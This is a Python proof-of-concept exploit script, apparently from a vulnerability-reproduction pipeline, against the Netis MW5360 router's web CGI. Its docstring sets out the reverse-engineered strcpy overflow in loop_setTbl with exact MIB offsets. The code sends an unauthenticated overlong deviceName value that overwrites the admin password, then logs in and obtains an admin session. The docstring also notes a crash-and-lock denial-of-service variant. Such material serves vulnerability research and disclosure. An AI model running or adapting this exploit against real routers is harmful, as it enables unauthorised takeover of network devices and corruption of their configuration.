#!/usr/bin/env python3
"""VULN-mw5360-100 — Netis Systems MW5360 V1.0.1.7563 unauthenticated MIB
out-of-bounds write via loop_setTbl type-2 strcpy -> admin password overwrite
and login bypass.  CWE-787 / CWE-121.

Reachability (netis.cgi.mips, MIPS32-LE, base 0x400000):

  POST /cgi-bin/skk_set.cgi
    -> skk_set 0x419790 -> loop_set 0x4193b4 (walks CGI_SET_FUNC_MAP 0x43b2a0;
       the form key `time_set` selects the `time_set` record)
    -> setTblList 0x41653c -> loop_setTbl 0x41552c (walks the libapmib MIB
       descriptor table copied/sorted to the struct at table base; each
       0x44-byte descriptor: name@+4, type@+0x2c, offset@+0x30,
       size@+0x38, stride@+0x3a, sub@+0x3c, flags@+0x40)

loop_setTbl, type 2 branch (0x415ee0):
    00415ee0..0x415f00   target = pMib + descriptor->offset
    00415f04  move $a0, $t8          ; target
    00415f08  lw   $a1, 0x34($fp)    ; raw form value
    00415f0c  jal  strcpy@plt (0x429a50)
  There is NO comparison against descriptor->size (0x38) anywhere in the
  branch; the same is true of the type-16 branch, which also ends with
  strcpy(pMib + offset, value) after Base64decode.

libapmib.so MIB descriptor table:
  deviceName  oid 0x158  type 2  offset 0x1b  size 0x41 (65)
  username    oid 0x15d  type 16 offset 0xc1  size 0x20 (32)
  password    oid 0x15e  type 16 offset 0xe1  size 0x40 (64)
  -> distance deviceName -> password: 0xe1 - 0x1b = 0xc6 = 198 bytes

Payload: `deviceName` = "A"*198 + "PWNED" (203 chars, no base64 - type 2 is
a raw string copy).  strcpy writes 204 bytes from pMib+0x1b through
pMib+0xe6, so it overwrites modelName..domainName, firstSetup, username and
finally the admin password field (0xe1) with "PWNED" + NUL.

Then POST /cgi-bin/login.cgi password=base64("PWNED"): login (0x421858)
decodes the form value and strcmp()s it with apmib_get(0x15e) (= the
password field).  Before the overflow the same request is rejected with
["21"]; after it, login returns ["SUCCESS", "<31-char session>"] and
skk_get routerState with that session reports login_flag="1".

The same unbounded strcpy also lets a single request walk across the whole
0xb000 SysV MIB segment: an overlong `backupImei` (offset 0xa86d) value
crosses pMib+0xb000 -> SIGSEGV in the CGI (boa.log segv_handler) and the
left-over lock makes the next skk_set request return ["LOCK"].

Checks in this PoC (all must hold for PASS):
  1. baseline: skk_get routerState (no Cookie) login_flag="0";
  2. baseline: login.cgi password=base64("PWNED") -> ["21"] (rejected) and
     login.cgi with no password param -> ["21"] ... skipped: default
     password is empty on a factory device, so no-password is not asserted;
  3. baseline readback: routerState username="" and modelName="MW5360";
  4. control: deviceName="MW5360CTL" (short, in bounds) -> ["SUCCESS"],
     routerState deviceName="MW5360CTL", modelName still "MW5360",
     username still "", login PWNED still ["21"];
  5. trigger: deviceName="A"*198+"PWNED" -> HTTP 200 ["SUCCESS"];
  6. readback: routerState username is no longer "" (it now carries the
     base64 of the overwritten bytes "A"*32+"PWNED"), modelName/venderName
     start with "A", domainName ends with "PWNED" -> adjacent MIB fields
     were overwritten by the strcpy;
  7. trigger: login.cgi password=base64("PWNED") -> ["SUCCESS", <session>],
     a 31+ char session token; login with another password -> ["21"];
  8. with Cookie: session=<token>, routerState login_flag="1" (an
     authenticated admin session).

Usage:
    python3 poc/vuln-mw5360-100-oobw-settbl-type2-mib.py --target http://127.0.0.1:PORT
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-100-oobw-settbl-type2-mib.py --target host:port
"""
import argparse
import base64
import json
import os
import re
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
LOGIN = "/cgi-bin/login.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"

FIELD = "deviceName"
FIELD_OFFSET = 0x1b
FIELD_SIZE = 65
PASSWORD_OFFSET = 0xe1
OVERFLOW_PAD = PASSWORD_OFFSET - FIELD_OFFSET   # 198
NEW_PASSWORD = "PWNED"
CTL_DEVNAME = "MW5360CTL"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("latin-1", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("latin-1", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def field_post(base, field, value, timeout=15):
    params = {"mode_name": "skk_set", "time_set": "1", "wl_link": "0", field: value}
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


def login(base, pw, timeout=15):
    body = urllib.parse.urlencode({"password": base64.b64encode(pw.encode()).decode()}).encode()
    return http_request(f"{base}{LOGIN}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=body, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def jf(body, key):
    m = re.search(r'"' + re.escape(key) + r'"\s*:\s*"([^"]*)"', body)
    return m.group(1) if m else None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    c = Checks()

    # 1. unauthenticated context -------------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    lf0 = jf(body, "login_flag") or "?"
    c.add("baseline: skk_get routerState (no Cookie) login_flag=0",
          st == 200 and lf0 == "0", f"HTTP {st} login_flag={lf0}")

    # 2. baseline: chosen password rejected ---------------------------------
    st, body = login(base, NEW_PASSWORD)
    c.add(f"baseline: login.cgi password=base64({NEW_PASSWORD!r}) -> [\"21\"] (rejected)",
          st == 200 and '"21"' in body, f"HTTP {st} body={body[:90]!r}")

    # 3. baseline readback ---------------------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    un0, mn0 = jf(body, "username"), jf(body, "modelName")
    c.add("baseline: routerState username='' and modelName='MW5360'",
          st == 200 and un0 == "" and mn0 == "MW5360",
          f"username={un0!r} modelName={mn0!r}")

    # 4. control: in-bounds deviceName does not touch neighbours ------------
    st, body = field_post(base, FIELD, CTL_DEVNAME)
    c.add(f"control: {FIELD}={CTL_DEVNAME!r} (in bounds, 9<65) -> [\"SUCCESS\"]",
          st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:90]!r}")
    st, body = http_request(f"{base}{STATE_QUERY}")
    dn1, mn1, un1 = jf(body, "deviceName"), jf(body, "modelName"), jf(body, "username")
    c.add("control: routerState deviceName changed, modelName='MW5360', username=''",
          dn1 == CTL_DEVNAME and mn1 == "MW5360" and un1 == "",
          f"deviceName={dn1!r} modelName={mn1!r} username={un1!r}")
    st, body = login(base, NEW_PASSWORD)
    c.add(f"control: after in-bounds write login.cgi password={NEW_PASSWORD!r} still [\"21\"]",
          st == 200 and '"21"' in body, f"HTTP {st} body={body[:90]!r}")

    # 5. trigger: 198-byte pad + PWNED overwrites password at pMib+0xe1 -----
    payload = "A" * OVERFLOW_PAD + NEW_PASSWORD
    st, body = field_post(base, FIELD, payload)
    c.add(f"trigger: {FIELD}=A*{OVERFLOW_PAD}+{NEW_PASSWORD!r} -> HTTP 200 [\"SUCCESS\"]",
          st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:90]!r}")

    # 6. readback: adjacent fields were corrupted ----------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    un2 = jf(body, "username") or ""
    mn2 = jf(body, "modelName") or ""
    vn2 = jf(body, "venderName") or ""
    dn2 = jf(body, "domainName") or ""
    un2_dec = ""
    try:
        un2_dec = base64.b64decode(un2 + "=" * (-len(un2) % 4)).decode("latin-1")
    except Exception:
        pass
    c.add("readback: routerState adjacent fields overwritten (username "
          "not empty, modelName/venderName start with A, domainName ends with PWNED)",
          st == 200 and un2 != "" and mn2.startswith("A") and vn2.startswith("A")
          and dn2.endswith(NEW_PASSWORD),
          f"username={un2[:40]!r}.. modelName={mn2[:12]!r} venderName={vn2[:8]!r} "
          f"domainName={dn2[-12:]!r} username_dec={un2_dec[:44]!r}")

    # 7. trigger: login with the overwritten password -------------------------
    st, body = login(base, NEW_PASSWORD)
    m = re.search(r'"SUCCESS"\s*,\s*"([^"]{20,})"', body)
    token = m.group(1) if m else None
    c.add(f"trigger: login.cgi password=base64({NEW_PASSWORD!r}) -> [\"SUCCESS\", "
          "<31-char session>]", st == 200 and token is not None,
          f"HTTP {st} body={body[:100]!r}")
    st, body = login(base, "WRONGPW")
    c.add("trigger: login.cgi with a different password still [\"21\"]",
          st == 200 and '"21"' in body, f"HTTP {st} body={body[:90]!r}")

    # 8. authenticated session with the returned token ------------------------
    lf2 = "?"
    if token:
        st, body = http_request(f"{base}{STATE_QUERY}",
                                headers={"Cookie": "session=" + token})
        lf2 = jf(body, "login_flag") or "?"
    c.add("session: skk_get routerState with Cookie session=<token> login_flag=1",
          lf2 == "1", f"login_flag={lf2}")

    if args.json:
        print(json.dumps({"checks": c.items}, ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi time_set=1 deviceName='A'*198+'PWNED' "
          "overflowed loop_setTbl type-2 strcpy(pMib+0x1b) past the 65-byte deviceName field "
          "into the admin password field at pMib+0xe1 (size 64); skk_get routerState: username "
          "''->'QUFB...', modelName 'MW5360'->'AAAA...', domainName ends with 'PWNED'; "
          "login.cgi password=base64('PWNED') went [\"21\"] -> [\"SUCCESS\", <31-char session>], "
          "cookie session login_flag=1; controls: in-bounds deviceName -> [\"SUCCESS\"], "
          "login still [\"21\"], wrong password after trigger [\"21\"], login_flag=0 before")
    finish("PASS" if c.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
